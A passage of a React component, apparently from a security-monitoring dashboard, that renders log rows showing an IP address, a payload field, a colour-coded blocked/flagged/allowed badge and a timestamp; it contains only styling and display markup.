                    <div key={index} className="flex items-center justify-between py-1 px-2 hover:bg-cyber-dark/60 rounded text-[10px] font-mono transition">
                      <div className="flex items-center gap-1.5 truncate max-w-[70%]">
                        <span className={`w-1.5 h-1.5 rounded-full ${
                          isBlocked ? "bg-red-500" : isFlagged ? "bg-amber-500 animate-pulse" : "bg-green-500"
                        }`}></span>
                        <span className="text-gray-400">{log.ip}</span>
                        <span className="text-gray-500 truncate" title={log.payload}>
                          - "{log.payload}"
                        </span>
                      </div>

                      <div className="flex items-center gap-2">
                        <span className={`text-[8px] font-bold px-1 rounded uppercase ${
                          isBlocked ? "bg-red-500/10 text-red-400 border border-red-500/20" :
                          isFlagged ? "bg-amber-500/10 text-amber-400 border border-amber-500/20" :
                          "bg-green-500/10 text-green-400 border border-green-500/20"
                        }`}>
                          {log.action}
                        </span>
                        <span className="text-[9px] text-gray-600 font-mono">
                          {log.timestamp}
                        </span>
                      </div>
                    </div>
                  );
                })}
              </div>
            </div>
          </div>
        </div>
        
      </div>
    </div>
  );
}
